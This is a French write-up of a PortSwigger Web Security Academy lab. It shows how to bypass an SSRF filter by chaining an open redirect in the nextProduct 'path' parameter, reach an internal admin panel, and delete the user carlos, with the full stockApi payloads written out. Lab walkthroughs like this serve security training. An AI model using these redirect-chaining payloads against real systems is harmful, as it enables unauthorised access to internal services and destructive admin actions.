---
icon: server
---

# Bypass SSRF via redirection ouverte

### SSRF with filter bypass via open redirection vulnerability

{% embed url="https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection" %}

Ce laboratoire utilise une fonctionnalité de vérification de stock qui récupère des données depuis un système interne.\
L’objectif consiste à modifier l’URL utilisée par le stock checker pour atteindre l’interface d’administration située sur : [**http://192.168.0.12:8080/admin**](http://192.168.0.12:8080/admin) Puis supprimer l’utilisateur _carlos_.

Le filtre côté serveur n’autorise que les URL internes à l’application, ce qui oblige à exploiter une vulnérabilité de redirection ouverte.

#### Analyse

Le paramètre contrôlé est :

```javascript
stockApi=/product/stock/check?productId=1%26storeId=1
```

Si l’on tente directement :

```javascript
stockApi=http://192.168.0.12:8080/admin
```

le serveur renvoie _Invalid external stock check URL 'Invalid URL'_ : les requêtes externes sont bloquées.

<figure><img src="../../.gitbook/assets/image (329).png" alt=""><figcaption></figcaption></figure>

Cependant, l’application comporte une fonctionnalité **nextProduct**, vulnerable à une redirection ouverte via le paramètre `path` :

{% code overflow="wrap" %}
```
https://0adc006f044883d082847e1d00a500b3.web-security-academy.net/product/nextProduct?currentProductId=1&path=/product?productId=2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (330).png" alt=""><figcaption></figcaption></figure>

Cette fonctionnalité permet de forcer le serveur à suivre une URL arbitraire vers laquelle il redirige.

#### Exploitation

On utilise donc le redirecteur interne comme relais vers le système interne :

```javascript
stockApi=/product/nextProduct?currentProductId=1%26path=http://192.168.0.12:8080/admin
```

<figure><img src="../../.gitbook/assets/image (331).png" alt=""><figcaption></figcaption></figure>

Une fois l’accès à l’interface admin obtenu via cette redirection, on supprime l’utilisateur _carlos_ :

{% code overflow="wrap" %}
```
stockApi=/product/nextProduct?currentProductId=1%26path=http://192.168.0.12:8080/admin/delete?username=carlos
```
{% endcode %}
